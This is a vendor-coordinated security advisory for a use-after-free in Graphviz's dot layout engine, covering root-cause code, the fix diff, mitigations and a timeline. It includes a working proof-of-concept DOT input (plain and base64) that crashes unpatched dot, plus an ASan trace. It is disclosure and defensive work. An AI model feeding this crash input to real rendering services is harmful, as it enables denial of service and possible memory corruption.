# Graphviz: Use-After-Free via `flat_reorder()` in `make_flat_edge()`

- **Advisory ID:** MCSAID-2025-018
- **CVE ID:** [CVE-2023-54428](https://www.cve.org/CVERecord?id=CVE-2023-54428)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** High (CVSS 7.8 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H)
- **CVSS 4.0:** 8.5 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Use-after-free (heap) leading to denial of service and potential memory corruption
- **Current state:** Fix released by vendor in Graphviz 16.1.1
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-416: Use After Free](https://cwe.mitre.org/data/definitions/416.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber (the same bug was independently reported in 2023 by kayoch1n)

---

## Summary

Graphviz before 16.1.1 contains a use-after-free in the `dot` layout engine. During crossing minimisation, `flat_reorder()` (`lib/dotgen/mincross.c`) rebuilds the left-to-right order of each rank from a temporary list. When flat (same-rank) edges with non-zero weight connect nodes inside clusters, that list can be incomplete, but the rank is rewritten from it anyway. The layout continues with an inconsistent rank order, and when the flat edges are later routed, `make_flat_edge()` (`lib/dotgen/dotsplines.c`) follows a stale pointer and reads freed heap memory.

A crafted DOT file crashes `dot` and applications that lay out graphs through `libgvc`. Because the layout keeps operating on dangling data, heap memory corruption cannot be ruled out.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.1 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.1 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.1 as affected. The CVE carries a 2023 identifier because the same defect was first reported upstream in March 2023 ([#2368](https://gitlab.com/graphviz/graphviz/-/issues/2368)); our report ([#2757](https://gitlab.com/graphviz/graphviz/-/issues/2757)) reproduced it on git master in October 2025 with a fuzzer-generated input and an AddressSanitizer trace.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can make it read freed heap memory. In practice this results in a crash (denial of service) or, depending on heap state, in bogus layout errors such as `in routesplines, illegal values of prev ... and next ...` followed by `lost ... edge`.

Since the stale pointers are subsequently used as layout objects, the issue is rated as memory corruption with potential impact on confidentiality and integrity in addition to availability. Code execution has not been demonstrated.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The reproducer is a 170-byte DOT file.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

`flat_reorder()` walks every rank that contains flat edges and builds a reverse topological order of its nodes in `temprank`. For each node it counts the *constraining* flat edges, i.e. flat edges with non-zero weight whose endpoints are both inside a cluster:

`lib/dotgen/mincross.c` ([Graphviz 16.1.0, lines 1298–1306](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/dotgen/mincross.c#L1298-L1306)):

```c
static bool constraining_flat_edge(Agraph_t *g, Agedge_t *e) {
  if (ED_weight(e) == 0)
    return false;
  if (!inside_cluster(g, agtail(e)))
    return false;
  if (!inside_cluster(g, aghead(e)))
    return false;
  return true;
}
```

Nodes without constraining flat edges are appended directly. Nodes with constraining edges are only appended by a `postorder()` walk that starts at a node without incoming constraining edges. A node that has an incoming constraining edge and is not reached by such a walk is never added to `temprank`:

`lib/dotgen/mincross.c` ([Graphviz 16.1.0, lines 1344–1378](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/dotgen/mincross.c#L1344-L1378)):

```c
    /* construct reverse topological sort order in temprank */
    for (i = 0; i < GD_rank(g)[r].n; i++) {
      if (GD_flip(g))
        v = GD_rank(g)[r].v[i];
      else
        v = GD_rank(g)[r].v[GD_rank(g)[r].n - i - 1];

      local_in_cnt = local_out_cnt = 0;
      for (size_t j = 0; j < ND_flat_in(v).size; j++) {
        flat_e = ND_flat_in(v).list[j];
        if (constraining_flat_edge(g, flat_e))
          local_in_cnt++;
      }
      for (size_t j = 0; j < ND_flat_out(v).size; j++) {
        flat_e = ND_flat_out(v).list[j];
        if (constraining_flat_edge(g, flat_e))
          local_out_cnt++;
      }
      if (local_in_cnt == 0 && local_out_cnt == 0)
        LIST_APPEND(&temprank, v);
      else {
        if (!MARK(v) && local_in_cnt == 0) {
          postorder(g, v, &temprank, r);
        }
      }
    }

    if (!LIST_IS_EMPTY(&temprank)) {
      if (!GD_flip(g)) {
        LIST_REVERSE(&temprank);
      }
      for (i = 0; i < GD_rank(g)[r].n; i++) {
        v = GD_rank(g)[r].v[i] = LIST_GET(&temprank, (size_t)i);
        ND_order(v) = i + base_order;
      }
```

The final loop nevertheless rewrites all `GD_rank(g)[r].n` slots of the rank from `temprank`. With an incomplete list the rank order installed here no longer matches the nodes that actually belong to the rank. Later passes trust `GD_rank(g)[r].v[]` and `ND_order()`; `make_flat_edge()` ends up dereferencing a pointer that does not refer to a live layout object.

According to the upstream fix, the triggering condition is `constraining_flat_edge()` returning true for an edge that enters the rank being reordered.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_15.dot`, reported in [#2757](https://gitlab.com/graphviz/graphviz/-/issues/2757)):

```dot
digraph{0[0=0,0=""]000""00line7->l00000[0=0]pack=0{00000000000}-000[0=0][0=0]{rank=same;0;076;0;006;0}[0=0][0=0]0->076[0=""]006->076[0=""]000->006[label="0"][0=""][0=""]}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_15.dot <<'EOF'
ZGlncmFwaHswWzA9MCwwPSIiXTAwMCIiMDBsaW5lNy0+bDAwMDAwWzA9MF1wYWNrPTB7MDAwMDAw
MDAwMDB9LTAwMFswPTBdWzA9MF17cmFuaz1zYW1lOzA7MDc2OzA7MDA2OzB9WzA9MF1bMD0wXTAt
PjA3NlswPSIiXTAwNi0+MDc2WzA9IiJdMDAwLT4wMDZbbGFiZWw9IjAiXVswPSIiXVswPSIiXX0=
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_15.dot
```

### ASan output

```
Warning: syntax ambiguity - badly delimited number '00l' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_15.dot splits into two tokens
=================================================================
==2019132==ERROR: AddressSanitizer: heap-use-after-free on address 0x512000011870 at pc 0x5cfc341b0290 bp 0x7fffc93c1230 sp 0x7fffc93c1220
READ of size 8 at 0x512000011870 thread T0
    #0 0x5cfc341b028f in make_flat_edge /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:1599
    #1 0x5cfc341b028f in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:417
    #2 0x5cfc341c0e73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #3 0x5cfc341a0884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #4 0x5cfc341a1b6a in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:478
    #5 0x5cfc341a1b6a in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #6 0x5cfc342d5408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #7 0x5cfc3419e834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #8 0x7dcf2302a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #9 0x7dcf2302a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #10 0x5cfc3419e604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x512000011870 is located 304 bytes inside of 320-byte region [0x512000011740,0x512000011880)
freed by thread T0 here:
    #0 0x7dcf23efc4d8 in free ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:52
    #1 0x7dcf23be0cbd in pango_glyph_string_free (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x15cbd) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #2 0x7dcf23beee05  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x23e05) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #3 0x7dcf23a96d3f in g_slist_foreach (/lib/x86_64-linux-gnu/libglib-2.0.so.0+0x77d3f) (BuildId: 1eb6131419edb83b2178b682829a6913cf682d75)
    #4 0x7dcf23bf9174 in pango_layout_line_unref (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2e174) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #5 0x7dcf23bef112  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x24112) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #6 0x7dcf23b8c61c in g_object_unref (/lib/x86_64-linux-gnu/libgobject-2.0.so.0+0x2461c) (BuildId: 8b1bcc30936d97f670e5b57b4ca68d127d4ba1c0)
    #7 0x7dcf23d9dbca  (/lib/x86_64-linux-gnu/libpangocairo-1.0.so.0+0x8bca) (BuildId: b63d867a50077977cd71c8a695a489520c32597c)
    #8 0x7dcf23bfea74  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x33a74) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #9 0x7dcf23bff5c7  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x345c7) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #10 0x7dcf23bf4b85  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29b85) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #11 0x7dcf23bf4f81  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29f81) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #12 0x7dcf23bf524e in pango_layout_get_size (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2a24e) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #13 0x7dcf23c01dac  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x36dac) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #14 0x7dcf23bf508d  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2a08d) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #15 0x5cfc3445aa5f in pango_textlayout /htp/graphviz/graphviz-git/plugin/pango/gvtextlayout_pango.c:250
    #16 0x5cfc342e2ba3 in gvtextlayout /htp/graphviz/graphviz-git/lib/gvc/gvtextlayout.c:43
    #17 0x5cfc343837a4 in textspan_size /htp/graphviz/graphviz-git/lib/common/textspan.c:97
    #18 0x5cfc34329964 in storeline /htp/graphviz/graphviz-git/lib/common/labels.c:40
    #19 0x5cfc3432d244 in make_simple_label /htp/graphviz/graphviz-git/lib/common/labels.c:98
    #20 0x5cfc3432db2d in make_label /htp/graphviz/graphviz-git/lib/common/labels.c:178
    #21 0x5cfc3438a8d6 in common_init_node /htp/graphviz/graphviz-git/lib/common/utils.c:439
    #22 0x5cfc3419fe48 in dot_init_node /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:46
    #23 0x5cfc3419fe48 in dot_init_node_edge /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:93
    #24 0x5cfc341a0737 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:301
    #25 0x5cfc341a1b6a in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:478
    #26 0x5cfc341a1b6a in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #27 0x5cfc342d5408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #28 0x5cfc3419e834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #29 0x7dcf2302a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #30 0x7dcf2302a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #31 0x5cfc3419e604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

previously allocated by thread T0 here:
    #0 0x7dcf23efc778 in realloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:85
    #1 0x7dcf23a82859 in g_realloc (/lib/x86_64-linux-gnu/libglib-2.0.so.0+0x63859) (BuildId: 1eb6131419edb83b2178b682829a6913cf682d75)
    #2 0x7dcf23be6995 in pango_glyph_string_set_size (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x1b995) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #3 0x7dcf23c168c5  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x4b8c5) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #4 0x7dcf23c0d39a  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x4239a) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #5 0x7dcf23c0dbc6 in pango_shape_item (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x42bc6) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #6 0x7dcf23bfc74b  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x3174b) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #7 0x7dcf23bfdcec  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x32cec) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #8 0x7dcf23c00357  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x35357) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #9 0x7dcf23bf477e in pango_layout_get_lines_readonly (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2977e) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #10 0x7dcf23d9db34  (/lib/x86_64-linux-gnu/libpangocairo-1.0.so.0+0x8b34) (BuildId: b63d867a50077977cd71c8a695a489520c32597c)
    #11 0x7dcf23bfea74  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x33a74) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #12 0x7dcf23bff5c7  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x345c7) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #13 0x7dcf23bf4b85  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29b85) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #14 0x7dcf23bf4f81  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29f81) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #15 0x7dcf23bf524e in pango_layout_get_size (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2a24e) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #16 0x7dcf23c01dac  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x36dac) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #17 0x7dcf23bf508d  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2a08d) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #18 0x5cfc3445aa5f in pango_textlayout /htp/graphviz/graphviz-git/plugin/pango/gvtextlayout_pango.c:250
    #19 0x5cfc342e2ba3 in gvtextlayout /htp/graphviz/graphviz-git/lib/gvc/gvtextlayout.c:43
    #20 0x5cfc343837a4 in textspan_size /htp/graphviz/graphviz-git/lib/common/textspan.c:97
    #21 0x5cfc34329964 in storeline /htp/graphviz/graphviz-git/lib/common/labels.c:40
    #22 0x5cfc3432d244 in make_simple_label /htp/graphviz/graphviz-git/lib/common/labels.c:98
    #23 0x5cfc3432db2d in make_label /htp/graphviz/graphviz-git/lib/common/labels.c:178
    #24 0x5cfc3438a8d6 in common_init_node /htp/graphviz/graphviz-git/lib/common/utils.c:439
    #25 0x5cfc3419fe48 in dot_init_node /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:46
    #26 0x5cfc3419fe48 in dot_init_node_edge /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:93
    #27 0x5cfc341a0737 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:301
    #28 0x5cfc341a1b6a in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:478
    #29 0x5cfc341a1b6a in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #30 0x5cfc342d5408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #31 0x5cfc3419e834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72

SUMMARY: AddressSanitizer: heap-use-after-free /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:1599 in make_flat_edge
==2019132==ABORTING
```

The faulting read is 8 bytes at offset 304 of a 320-byte block that had been allocated and released by the text layout library while node labels were measured. The pointer followed by `make_flat_edge()` therefore points into unrelated, already freed heap memory, which is consistent with an inconsistent rank order rather than a classic double use of one object.

On builds without AddressSanitizer the same defect was reported in [#2368](https://gitlab.com/graphviz/graphviz/-/issues/2368) as `Error: in routesplines, illegal values of prev 1 and next 1, line 441` followed by `Error: lost 376 256 edge`, and as a crash with clustered subgraphs.

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix makes `flat_reorder()` notice that it cannot build a complete order for a rank and leave that rank untouched instead of installing a partial one:

```diff
--- a/lib/dotgen/mincross.c
+++ b/lib/dotgen/mincross.c
@@ -1341,6 +1341,7 @@ static void flat_reorder(graph_t *g) {
     LIST_CLEAR(&temprank);
 
     /* construct reverse topological sort order in temprank */
+    bool valid_rank = true;
     for (i = 0; i < GD_rank(g)[r].n; i++) {
       if (GD_flip(g))
         v = GD_rank(g)[r].v[i];
@@ -1360,14 +1361,15 @@ static void flat_reorder(graph_t *g) {
       }
       if (local_in_cnt == 0 && local_out_cnt == 0)
         LIST_APPEND(&temprank, v);
-      else {
-        if (!MARK(v) && local_in_cnt == 0) {
-          postorder(g, v, &temprank, r);
-        }
+      else if (!MARK(v) && local_in_cnt == 0) {
+        postorder(g, v, &temprank, r);
+      } else {
+        valid_rank = false;
+        break;
       }
     }
 
-    if (!LIST_IS_EMPTY(&temprank)) {
+    if (valid_rank && !LIST_IS_EMPTY(&temprank)) {
       if (!GD_flip(g)) {
         LIST_REVERSE(&temprank);
       }
```

The 16.1.1 changelog lists this as "A crash when using cluster subgraphs has been fixed. #2368, #2854".

- Upstream fix: [`9fb21f5700f8`](https://gitlab.com/graphviz/graphviz/-/commit/9fb21f5700f80d85bb6315917cce67fd89944645) – dotgen flat_reorder: fix: bail out if incoming edges are constrained
- Released in [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1) (2026-11-08)

---

## Recommendations

- Upgrade to Graphviz 16.1.1 or later, or backport the upstream fix listed above.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2023-03-29 – Same underlying bug independently reported upstream by kayoch1n (GitLab issue #2368)
- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2757)
- 2026-09-19 – Fix committed upstream (`9fb21f57`); issue #2368 closed
- 2026-11-03 – Issue #2757 closed
- 2026-11-08 – Graphviz 16.1.1 released with the fix
- 2026-12-17 – CVE-2023-54428 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2757 – AddressSanitizer: heap-use-after-free lib/dotgen/dotsplines.c:1599 in make_flat_edge](https://gitlab.com/graphviz/graphviz/-/issues/2757)
- GitLab issue: [#2368 – Invalid values prev 1 and next 1 in routesplines](https://gitlab.com/graphviz/graphviz/-/issues/2368)
- Upstream fix: [dotgen flat_reorder: fix: bail out if incoming edges are constrained](https://gitlab.com/graphviz/graphviz/-/commit/9fb21f5700f80d85bb6315917cce67fd89944645)
- Release: [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1)
- [Graphviz forum: Bug report – clustered subgraph leads to crash in dot](https://forum.graphviz.org/t/bug-report-clustered-subgraph-leads-to-crash-in-dot/3395)
- CVE record: [CVE-2023-54428](https://www.cve.org/CVERecord?id=CVE-2023-54428)
- VulnCheck advisory: [Graphviz before 16.1.1 Use-After-Free via flat_reorder in makeflatedge](https://www.vulncheck.com/advisories/graphviz-before-16.1.1-use-after-free-via-flat-reorder-in-makeflatedge)
- Marlink Cyber Security Advisory: [MCSAID-2025-018](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-018-graphviz-use-after-free-flat-reorder-make-flat-edge.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
